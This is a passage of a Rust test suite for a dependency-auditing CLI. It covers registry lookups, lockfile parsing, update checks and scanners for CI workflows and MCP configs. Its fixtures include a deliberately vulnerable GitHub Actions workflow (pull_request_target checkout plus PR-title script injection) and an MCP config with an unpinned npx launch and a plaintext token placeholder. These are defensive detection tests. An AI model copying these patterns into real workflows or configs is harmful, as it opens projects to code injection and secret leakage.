        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["ecosystem"], "nuget");
    assert_eq!(value["version"], "13.0.1");
    let not_checked = value["not_checked"].as_array().unwrap();
    for signal in ["execution", "maintainers", "repository", "downloads"] {
        assert!(not_checked.iter().any(|entry| entry == signal), "{signal}");
    }
}

#[test]
fn audit_reads_nuget_packages_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("packages.lock.json"),
        r#"{
            "version": 1,
            "dependencies": {
                "net8.0": {
                    "Newtonsoft.Json": { "type": "Direct", "resolved": "13.0.1" },
                    "My.Project": { "type": "Project" }
                }
            }
        }"#,
    )
    .unwrap();

    let registry = nuget_registry("newtonsoft.json");
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "packages.lock.json", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "Newtonsoft.Json");
    assert_eq!(value["errors"].as_array().unwrap().len(), 0);
}

#[test]
fn unknown_nuget_package_is_a_tool_error() {
    let registry = nuget_registry("newtonsoft.json");
    registry
        .command()
        .args(["nuget", "Ghost.Package"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("was not found on NuGet"));
}

#[test]
fn maven_reports_metadata_and_missing_signals() {
    let mut routes = HashMap::new();
    routes.insert(
        "/solrsearch/select?q=g:%22org.slf4j%22+AND+a:%22slf4j-api%22&core=gav&rows=200&wt=json"
            .to_string(),
        (
            200,
            r#"{
                "response": {
                    "docs": [
                        { "v": "2.0.17", "timestamp": 1740501794416 },
                        { "v": "1.7.36", "timestamp": 1635900000000 }
                    ]
                }
            }"#
            .to_string(),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["maven", "org.slf4j:slf4j-api", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["ecosystem"], "maven");
    assert_eq!(value["version"], "2.0.17");
    let not_checked = value["not_checked"].as_array().unwrap();
    for signal in [
        "execution",
        "maintainers",
        "repository",
        "downloads",
        "deprecation",
    ] {
        assert!(not_checked.iter().any(|entry| entry == signal), "{signal}");
    }
}

#[test]
fn maven_exact_version_is_audited() {
    // A recent timestamp keeps this test independent of the date-dependent
    // unmaintained-package signal.
    let recent = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis()
        - 30 * 24 * 60 * 60 * 1000;
    let mut routes = HashMap::new();
    routes.insert(
        "/solrsearch/select?q=g:%22org.slf4j%22+AND+a:%22slf4j-api%22+AND+v:%221.7.36%22&core=gav&rows=200&wt=json"
            .to_string(),
        (
            200,
            format!(
                r#"{{ "response": {{ "numFound": 1, "docs": [
                {{ "v": "1.7.36", "timestamp": {recent} }}
            ] }} }}"#
            ),
        ),
    );
    // A pinned query cannot see history; first-seen comes from this query.
    routes.insert(
        "/solrsearch/select?q=g:%22org.slf4j%22+AND+a:%22slf4j-api%22&core=gav&rows=200&wt=json"
            .to_string(),
        (
            200,
            format!(
                r#"{{ "response": {{ "numFound": 2, "docs": [
                {{ "v": "1.7.36", "timestamp": {recent} }},
                {{ "v": "1.0.0", "timestamp": 1200000000000 }}
            ] }} }}"#
            ),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["maven", "org.slf4j:slf4j-api@1.7.36", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["version"], "1.7.36");
    assert!(
        registry
            .requests()
            .iter()
            .any(|path| path.contains("a:%22slf4j-api%22&core=gav&rows=200")),
        "the unfiltered history was not requested: {:?}",
        registry.requests()
    );
}

#[test]
fn unknown_maven_artifact_is_a_tool_error() {
    let mut routes = HashMap::new();
    routes.insert(
        "/solrsearch/select?q=g:%22org.slf4j%22+AND+a:%22slf4j-api%22&core=gav&rows=200&wt=json"
            .to_string(),
        (200, r#"{ "response": { "docs": [] } }"#.to_string()),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .args(["maven", "org.slf4j:slf4j-api"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("was not found on Maven Central"));
}

#[test]
fn maven_dependency_tree_is_audited_as_a_tree() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("maven-tree.txt"),
        r#"com.example:shop:jar:1.0.0
+- org.slf4j:slf4j-api:jar:1.7.36:compile
\- com.google.guava:guava:jar:32.0.0-jre:compile
"#,
    )
    .unwrap();
    // A recent timestamp keeps this test independent of the date-dependent
    // unmaintained-package signal.
    let recent = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis()
        - 30 * 24 * 60 * 60 * 1000;
    let mut routes = HashMap::new();
    for (group, artifact, version) in [
        ("org.slf4j", "slf4j-api", "1.7.36"),
        ("com.google.guava", "guava", "32.0.0-jre"),
    ] {
        routes.insert(
            format!(
                "/solrsearch/select?q=g:%22{group}%22+AND+a:%22{artifact}%22+AND+v:%22{version}%22&core=gav&rows=200&wt=json"
            ),
            (
                200,
                format!(
                    r#"{{ "response": {{ "numFound": 1, "docs": [ {{ "v": "{version}", "timestamp": {recent} }} ] }} }}"#
                ),
            ),
        );
    }
    routes.insert(
        "/v1/querybatch".to_string(),
        (
            200,
            r#"{"results":[{"vulns":[]},{"vulns":[]}]}"#.to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "maven-tree.txt", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let names: Vec<&str> = value["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|package| package["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, vec!["com.google.guava:guava", "org.slf4j:slf4j-api"]);
    assert_eq!(value["packages"][0]["version"], "32.0.0-jre");
}

#[test]
fn maven_requires_group_and_artifact() {
    let mut routes = HashMap::new();
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .args(["maven", "slf4j-api"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("group:artifact"));
}

const COMPOSER_P2: &str = r#"{
    "packages": {
        "monolog/monolog": [
            {
                "version": "3.13.0",
                "time": "2024-06-01T10:43:05+00:00",
                "source": { "url": "https://github.com/Seldaek/monolog.git" }
            },
            {
                "version": "3.0.0",
                "time": "2024-01-01T00:00:00+00:00",
                "source": { "url": "https://github.com/Seldaek/monolog.git" }
            }
        ]
    }
}"#;

const COMPOSER_PACKAGE: &str = r#"{
    "package": {
        "name": "monolog/monolog",
        "repository": "https://github.com/Seldaek/monolog",
        "maintainers": [{ "name": "Seldaek" }],
        "abandoned": false
    }
}"#;

fn composer_routes() -> HashMap<String, (u16, String)> {
    let mut routes = HashMap::new();
    routes.insert(
        "/p2/monolog/monolog.json".to_string(),
        (200, COMPOSER_P2.to_string()),
    );
    routes.insert(
        "/packages/monolog/monolog.json".to_string(),
        (200, COMPOSER_PACKAGE.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    routes
}

#[test]
fn composer_reports_maintainers_and_missing_signals() {
    let registry = MockRegistry::start(composer_routes());
    let output = registry
        .command()
        .args(["composer", "Monolog/Monolog", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["ecosystem"], "composer");
    assert_eq!(value["name"], "monolog/monolog");
    assert_eq!(value["version"], "3.13.0");
    assert_eq!(
        value["repository"],
        "https://github.com/Seldaek/monolog.git"
    );
    let not_checked = value["not_checked"].as_array().unwrap();
    for signal in ["execution", "downloads"] {
        assert!(not_checked.iter().any(|entry| entry == signal), "{signal}");
    }
    assert!(
        !not_checked.iter().any(|entry| entry == "maintainers"),
        "maintainers were fetched"
    );
}

#[test]
fn audit_reads_composer_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("composer.lock"),
        r#"{
            "packages": [
                { "name": "monolog/monolog", "version": "3.0.0" }
            ],
            "packages-dev": []
        }"#,
    )
    .unwrap();

    let registry = MockRegistry::start(composer_routes());
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "composer.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "monolog/monolog");
    assert_eq!(value["packages"][0]["version"], "3.0.0");
    assert_eq!(value["errors"].as_array().unwrap().len(), 0);
}

#[test]
fn unknown_composer_package_is_a_tool_error() {
    let registry = MockRegistry::start(composer_routes());
    registry
        .command()
        .args(["composer", "ghost/package"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("was not found on Packagist"));
}

#[test]
fn audit_reads_gradle_lockfile() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("gradle.lockfile"),
        "# This is a Gradle generated file for dependency locking.\n\
         org.slf4j:slf4j-api:1.7.36=compileClasspath, runtimeClasspath\n\
         empty=annotationProcessor\n",
    )
    .unwrap();

    // A recent timestamp keeps this parsing test independent of the
    // unmaintained-package signal, which is date-dependent.
    let recent = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis()
        - 30 * 24 * 60 * 60 * 1000;
    let mut routes = HashMap::new();
    routes.insert(
        "/solrsearch/select?q=g:%22org.slf4j%22+AND+a:%22slf4j-api%22+AND+v:%221.7.36%22&core=gav&rows=200&wt=json"
            .to_string(),
        (
            200,
            format!(
                r#"{{ "response": {{ "numFound": 1, "docs": [
                {{ "v": "1.7.36", "timestamp": {recent} }}
            ] }} }}"#
            ),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "gradle.lockfile", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "org.slf4j:slf4j-api");
    assert_eq!(value["packages"][0]["version"], "1.7.36");
    assert_eq!(value["errors"].as_array().unwrap().len(), 0);
}

#[test]
fn audit_reads_legacy_nuget_packages_config() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("packages.config"),
        r#"<?xml version="1.0" encoding="utf-8"?>
<packages>
  <package id="Newtonsoft.Json" version="13.0.1" targetFramework="net472" />
  <package id="Broken.Without.Version" targetFramework="net472" />
</packages>
"#,
    )
    .unwrap();

    let registry = nuget_registry("newtonsoft.json");
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "packages.config", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "Newtonsoft.Json");
    assert_eq!(value["errors"][0]["package"], "Broken.Without.Version");
}

const GOOGLE_METADATA: &str = r#"<?xml version='1.0' encoding='UTF-8'?>
<metadata>
  <groupId>androidx.core</groupId>
  <artifactId>core-ktx</artifactId>
  <versioning>
    <versions>
      <version>1.12.0</version>
      <version>1.13.1</version>
    </versions>
  </versioning>
</metadata>"#;

#[test]
fn maven_reads_androidx_from_google_maven() {
    let mut routes = HashMap::new();
    routes.insert(
        "/androidx/core/core-ktx/maven-metadata.xml".to_string(),
        (200, GOOGLE_METADATA.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["maven", "androidx.core:core-ktx@1.13.1", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["version"], "1.13.1");
    assert_eq!(
        value["review_url"],
        "https://maven.google.com/web/index.html#androidx.core:core-ktx:1.13.1"
    );
    let not_checked = value["not_checked"].as_array().unwrap();
    for signal in [
        "execution",
        "maintainers",
        "repository",
        "downloads",
        "deprecation",
    ] {
        assert!(not_checked.iter().any(|entry| entry == signal), "{signal}");
    }
    // Google metadata has no publish times.
    assert!(not_checked.iter().any(|entry| entry == "freshness"));
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["title"] == "advisory coverage may be incomplete"),
        "missing Google Maven coverage note: {}",
        value["findings"]
    );
}

#[test]
fn update_reports_a_newer_release_and_exits_one_with_check() {
    let mut routes = HashMap::new();
    routes.insert(
        "/repos/nassih-yassine/Dep-Vet/releases/latest".to_string(),
        (
            200,
            r#"{"tag_name":"v9.9.9","html_url":"https://github.com/nassih-yassine/Dep-Vet/releases/tag/v9.9.9"}"#
                .to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);
    registry
        .command_with(&[("DEPVET_UPDATE_BASE", &registry.base)])
        .args(["update", "--check"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("latest   9.9.9"))
        .stdout(predicate::str::contains(
            "release  https://github.com/nassih-yassine/Dep-Vet/releases/tag/v9.9.9",
        ));
}

#[test]
fn update_reports_current_when_the_tag_matches() {
    let version = env!("CARGO_PKG_VERSION");
    let mut routes = HashMap::new();
    routes.insert(
        "/repos/nassih-yassine/Dep-Vet/releases/latest".to_string(),
        (
            200,
            format!(
                r#"{{"tag_name":"v{version}","html_url":"https://github.com/nassih-yassine/Dep-Vet/releases/tag/v{version}"}}"#
            ),
        ),
    );
    let registry = MockRegistry::start(routes);
    registry
        .command_with(&[("DEPVET_UPDATE_BASE", &registry.base)])
        .args(["update", "--check"])
        .assert()
        .success()
        .stdout(predicate::str::contains("is the latest release"));
}

#[test]
fn update_json_has_stable_fields() {
    let mut routes = HashMap::new();
    routes.insert(
        "/repos/nassih-yassine/Dep-Vet/releases/latest".to_string(),
        (
            200,
            r#"{"tag_name":"v9.9.9","html_url":"https://github.com/nassih-yassine/Dep-Vet/releases/tag/v9.9.9"}"#
                .to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);
    let output = registry
        .command_with(&[("DEPVET_UPDATE_BASE", &registry.base)])
        .args(["update", "--json"])
        .assert()
        .success()
        .get_output()
        .stdout
        .clone();
    let payload: serde_json::Value = serde_json::from_slice(&output).expect("json");
    assert_eq!(payload["latest"], "9.9.9");
    assert_eq!(payload["update_available"], true);
    assert!(payload["release_url"].as_str().is_some());
    assert!(payload["channel"].as_str().is_some());
}

#[test]
fn update_failure_exits_three_not_two() {
    let mut routes = HashMap::new();
    routes.insert(
        "/repos/nassih-yassine/Dep-Vet/releases/latest".to_string(),
        (500, "boom".to_string()),
    );
    let registry = MockRegistry::start(routes);
    registry
        .command_with(&[("DEPVET_UPDATE_BASE", &registry.base)])
        .args(["update", "--check"])
        .assert()
        .code(3);
}

const UNSAFE_WORKFLOW: &str = r#"name: ci
on: pull_request_target
jobs:
  test:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.pull_request.title }}"
"#;

#[test]
fn workflows_scan_finds_high_risk_patterns() {
    let directory = tempfile::tempdir().unwrap();
    let workflows = directory.path().join(".github").join("workflows");
    std::fs::create_dir_all(&workflows).unwrap();
    std::fs::write(workflows.join("ci.yml"), UNSAFE_WORKFLOW).unwrap();

    let output = dep_vet()
        .current_dir(directory.path())
        .args(["workflows", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["files"].as_array().unwrap().len(), 1);
    assert_eq!(value["verdict"], "high");
    let rules: Vec<&str> = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|finding| finding["id"].as_str().unwrap())
        .collect();
    for expected in [
        "workflow-action-unpinned",
        "workflow-pr-target-checkout",
        "workflow-script-injection",
    ] {
        assert!(rules.contains(&expected), "{rules:?}");
    }
    assert_eq!(value["findings"][0]["confidence"], "medium");
    assert!(value["findings"].as_array().unwrap().iter().all(|finding| {
        finding["evidence"]
            .as_array()
            .unwrap()
            .iter()
            .any(|evidence| {
                evidence["url"]
                    .as_str()
                    .is_some_and(|url| url.starts_with("https://"))
            })
    }));

    dep_vet()
        .current_dir(directory.path())
        .args(["workflows"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains(
            "pull_request_target checks out untrusted code",
        ))
        .stdout(predicate::str::contains("ci.yml:8"))
        .stdout(predicate::str::contains("HIGH (exit 2)"));
}

#[test]
fn workflows_scan_takes_an_explicit_file() {
    let directory = tempfile::tempdir().unwrap();
    let file = directory.path().join("release.yaml");
    std::fs::write(&file, "- uses: some/action@main\n").unwrap();

    dep_vet()
        .args(["workflows", file.to_str().unwrap()])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("1 file"))
        .stdout(predicate::str::contains("pin the full commit SHA"));
}

#[test]
fn workflows_scan_of_a_missing_explicit_path_is_a_tool_error() {
    let directory = tempfile::tempdir().unwrap();
    let missing = directory.path().join("nope");
    dep_vet()
        .args(["workflows", missing.to_str().unwrap()])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("not a file or directory"));
}

#[test]
fn workflows_scan_without_a_default_directory_is_clean_and_says_nothing_to_scan() {
    let directory = tempfile::tempdir().unwrap();
    dep_vet()
        .current_dir(directory.path())
        .args(["workflows"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("no .yml or .yaml files"));
}

#[test]
fn workflows_scan_of_an_empty_directory_is_clean() {
    let directory = tempfile::tempdir().unwrap();
    dep_vet()
        .args(["workflows", directory.path().to_str().unwrap()])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("no .yml or .yaml files"));
}

#[test]
fn both_scanners_state_the_scope_they_cannot_cover() {
    let directory = tempfile::tempdir().unwrap();
    let workflows = directory.path().join(".github").join("workflows");
    std::fs::create_dir_all(&workflows).unwrap();
    std::fs::write(workflows.join("ci.yml"), "name: ci\non: push\njobs: {}\n").unwrap();
    std::fs::write(
        directory.path().join(".mcp.json"),
        r#"{"mcpServers":{"local":{"command":"node","args":["server.js"]}}}"#,
    )
    .unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["workflows"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("zizmor"))
        .stdout(predicate::str::contains("text pass only"));
    let output = dep_vet()
        .current_dir(directory.path())
        .args(["workflows", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["not_checked"][0]
            .as_str()
            .is_some_and(|scope| scope.contains("text pass only")),
        "{value}"
    );

    dep_vet()
        .current_dir(directory.path())
        .args(["mcp-config"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("servers are never started"))
        .stdout(predicate::str::contains("text pass only"));
    let output = dep_vet()
        .current_dir(directory.path())
        .args(["mcp-config", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["not_checked"][0]
            .as_str()
            .is_some_and(|scope| scope.contains("servers are never started")),
        "{value}"
    );
}

const UNSAFE_MCP_CONFIG: &str = r#"{
  "mcpServers": {
    "filesystem": {
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-filesystem@latest"],
      "env": { "GITHUB_TOKEN": "ghp_literal_secret" }
    }
  }
}"#;

#[test]
fn mcp_config_flags_unpinned_servers_and_plaintext_secrets() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(directory.path().join(".mcp.json"), UNSAFE_MCP_CONFIG).unwrap();

    let output = dep_vet()
        .current_dir(directory.path())
        .args(["mcp-config", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["servers"], 1);
    assert_eq!(value["verdict"], "high");
    let rules: Vec<&str> = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|finding| finding["id"].as_str().unwrap())
        .collect();
    for expected in [
        "mcp-remote-launch",
        "mcp-unpinned-package",
        "mcp-plaintext-secret",
    ] {
        assert!(rules.contains(&expected), "{rules:?}");
    }
    assert!(
        !output
            .windows(b"ghp_literal_secret".len())
            .any(|window| window == b"ghp_literal_secret"),
        "the secret value must never be echoed"
    );

    dep_vet()
        .current_dir(directory.path())
        .args(["mcp-config"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("secret is stored in plaintext"))
        .stdout(predicate::str::contains("filesystem (env.GITHUB_TOKEN)"))
        .stdout(predicate::str::contains("HIGH (exit 2)"));
}

#[test]
fn mcp_config_finds_cursor_configs_and_local_servers_stay_clean() {
    let directory = tempfile::tempdir().unwrap();
    let cursor = directory.path().join(".cursor");
    std::fs::create_dir_all(&cursor).unwrap();
    std::fs::write(
        cursor.join("mcp.json"),
        r#"{"mcpServers":{"local":{"command":"node","args":["server.js"]}}}"#,
    )
    .unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["mcp-config"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("1 file, 1 server"))
        .stdout(predicate::str::contains("no findings"));
}

#[test]
fn mcp_config_rejects_a_missing_path_or_malformed_json() {
    let directory = tempfile::tempdir().unwrap();
    dep_vet()
        .args([
            "mcp-config",
            directory.path().join("nope.json").to_str().unwrap(),
        ])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("not a file or directory"));

    let broken = directory.path().join("broken.json");
    std::fs::write(&broken, "{ not json").unwrap();
    dep_vet()
        .args(["mcp-config", broken.to_str().unwrap()])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("not valid JSON"));
}

#[cfg(unix)]
#[test]
fn mcp_config_user_scan_adds_home_configs() {
    let home = tempfile::tempdir().unwrap();
    std::fs::write(
        home.path().join(".claude.json"),
        r#"{"mcpServers":{"home":{"command":"node","args":["server.js"]}}}"#,
    )
    .unwrap();
    let project = tempfile::tempdir().unwrap();
    std::fs::write(
        project.path().join(".mcp.json"),
        r#"{"mcpServers":{"local":{"command":"node","args":["server.js"]}}}"#,
    )
    .unwrap();

    dep_vet()
        .current_dir(project.path())
        .env("HOME", home.path())
        .env_remove("USERPROFILE")
        .env_remove("APPDATA")
        .args(["mcp-config", "--user"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("2 files, 2 servers"));
}

fn maven_pom(extra: &str) -> String {
    format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0">
{extra}
</project>"#
    )
}

#[test]
fn maven_plan_resolves_parent_management_and_exclusions() {
    let mut routes = HashMap::new();
    routes.insert(
        "/com/example/parent/1.0.0/parent-1.0.0.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<groupId>com.example</groupId><artifactId>parent</artifactId><version>1.0.0</version>
                <properties><lib.version>2.3.4</lib.version></properties>
                <dependencyManagement><dependencies><dependency>
                  <groupId>com.example</groupId><artifactId>lib</artifactId><version>${lib.version}</version>
                </dependency></dependencies></dependencyManagement>"#,
            ),
        ),
    );
    routes.insert(
        "/com/example/app/1.0.0/app-1.0.0.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<parent><groupId>com.example</groupId><artifactId>parent</artifactId><version>1.0.0</version></parent>
                <groupId>com.example</groupId><artifactId>app</artifactId><version>1.0.0</version>
                <dependencies>
                  <dependency><groupId>com.example</groupId><artifactId>lib</artifactId>
                    <exclusions><exclusion><groupId>com.example</groupId><artifactId>leaf</artifactId></exclusion></exclusions>
                  </dependency>
                  <dependency><groupId>com.example</groupId><artifactId>test-only</artifactId><version>1.0</version><scope>test</scope></dependency>
                  <dependency><groupId>com.example</groupId><artifactId>opt</artifactId><version>1.0</version><optional>true</optional></dependency>
                </dependencies>"#,
            ),
        ),
    );
    routes.insert(
        "/com/example/lib/2.3.4/lib-2.3.4.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<groupId>com.example</groupId><artifactId>lib</artifactId><version>2.3.4</version>
                <dependencies>
                  <dependency><groupId>com.example</groupId><artifactId>leaf</artifactId><version>1.0.0</version></dependency>
                  <dependency><groupId>com.example</groupId><artifactId>kept</artifactId><version>1.0.0</version><scope>runtime</scope></dependency>
                </dependencies>"#,
            ),
        ),
    );
    routes.insert(
        "/com/example/kept/1.0.0/kept-1.0.0.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<groupId>com.example</groupId><artifactId>kept</artifactId><version>1.0.0</version>"#,
            ),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["plan", "maven", "com.example:app@1.0.0", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let nodes: Vec<(&str, &str)> = value["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|node| {
            (
                node["name"].as_str().unwrap(),
                node["version"].as_str().unwrap(),
            )
        })
        .collect();
    assert_eq!(
        nodes,
        vec![
            ("com.example:app", "1.0.0"),
            ("com.example:lib", "2.3.4"),
            ("com.example:kept", "1.0.0"),
        ],
        "test/optional/excluded dependencies must not appear"
    );
    assert_eq!(value["unresolved"].as_array().unwrap().len(), 0);
}

#[test]
fn maven_plan_reads_imported_boms() {
    let mut routes = HashMap::new();
    routes.insert(
        "/com/example/app/1.0.0/app-1.0.0.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<groupId>com.example</groupId><artifactId>app</artifactId><version>1.0.0</version>
                <dependencyManagement><dependencies><dependency>
                  <groupId>com.example</groupId><artifactId>bom</artifactId><version>1.0.0</version>
                  <type>pom</type><scope>import</scope>
                </dependency><dependency>
                  <groupId>com.example</groupId><artifactId>missing-bom</artifactId><version>1.0.0</version>
                  <type>pom</type><scope>import</scope>
                </dependency></dependencies></dependencyManagement>
                <dependencies><dependency><groupId>com.example</groupId><artifactId>lib</artifactId></dependency></dependencies>"#,
            ),
        ),
    );
    routes.insert(
        "/com/example/bom/1.0.0/bom-1.0.0.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<groupId>com.example</groupId><artifactId>bom</artifactId><version>1.0.0</version>
                <dependencyManagement><dependencies><dependency>
                  <groupId>com.example</groupId><artifactId>lib</artifactId><version>9.9.9</version>
                </dependency></dependencies></dependencyManagement>"#,
            ),
        ),
    );
    routes.insert(
        "/com/example/lib/9.9.9/lib-9.9.9.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<groupId>com.example</groupId><artifactId>lib</artifactId><version>9.9.9</version>"#,
            ),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["plan", "maven", "com.example:app@1.0.0", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["nodes"][1]["name"], "com.example:lib");
    assert_eq!(value["nodes"][1]["version"], "9.9.9");
    assert!(
        value["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|note| note.as_str().unwrap_or_default().contains("missing-bom")),
        "a BOM that could not be read must be disclosed: {value}"
    );
}

#[test]
fn maven_plan_reports_missing_poms_and_ranges_as_incomplete() {
    let mut routes = HashMap::new();
    routes.insert(
        "/com/example/app/1.0.0/app-1.0.0.pom".to_string(),
        (
            200,
            maven_pom(
                r#"<groupId>com.example</groupId><artifactId>app</artifactId><version>1.0.0</version>
                <dependencies>
                  <dependency><groupId>com.example</groupId><artifactId>missing</artifactId><version>1.0.0</version></dependency>
                  <dependency><groupId>com.example</groupId><artifactId>range</artifactId><version>[1.0,2.0)</version></dependency>
                </dependencies>"#,
            ),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["plan", "maven", "com.example:app@1.0.0", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let unresolved = value["unresolved"].as_array().unwrap();
    assert_eq!(unresolved.len(), 2);
    assert!(unresolved.iter().any(|entry| {
        entry["reason"]
            .as_str()
            .unwrap()
            .contains("could not fetch")
    }));
    assert!(
        unresolved
            .iter()
            .any(|entry| entry["reason"].as_str().unwrap().contains("ranges"))
    );
}

#[test]
fn maven_plan_reads_a_local_pom() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("pom.xml"),
        maven_pom(
            r#"<groupId>com.example</groupId><artifactId>local-app</artifactId><version>0.1.0</version>
            <properties><lib.version>1.2.3</lib.version></properties>
            <dependencies><dependency>
              <groupId>com.example</groupId><artifactId>lib</artifactId><version>${lib.version}</version>
            </dependency></dependencies>"#,
        ),
    )
    .unwrap();
    let mut routes = HashMap::new();
    routes.insert(
        "/com/example/lib/1.2.3/lib-1.2.3.pom".to_string(),
        (
            200,
            maven_pom(
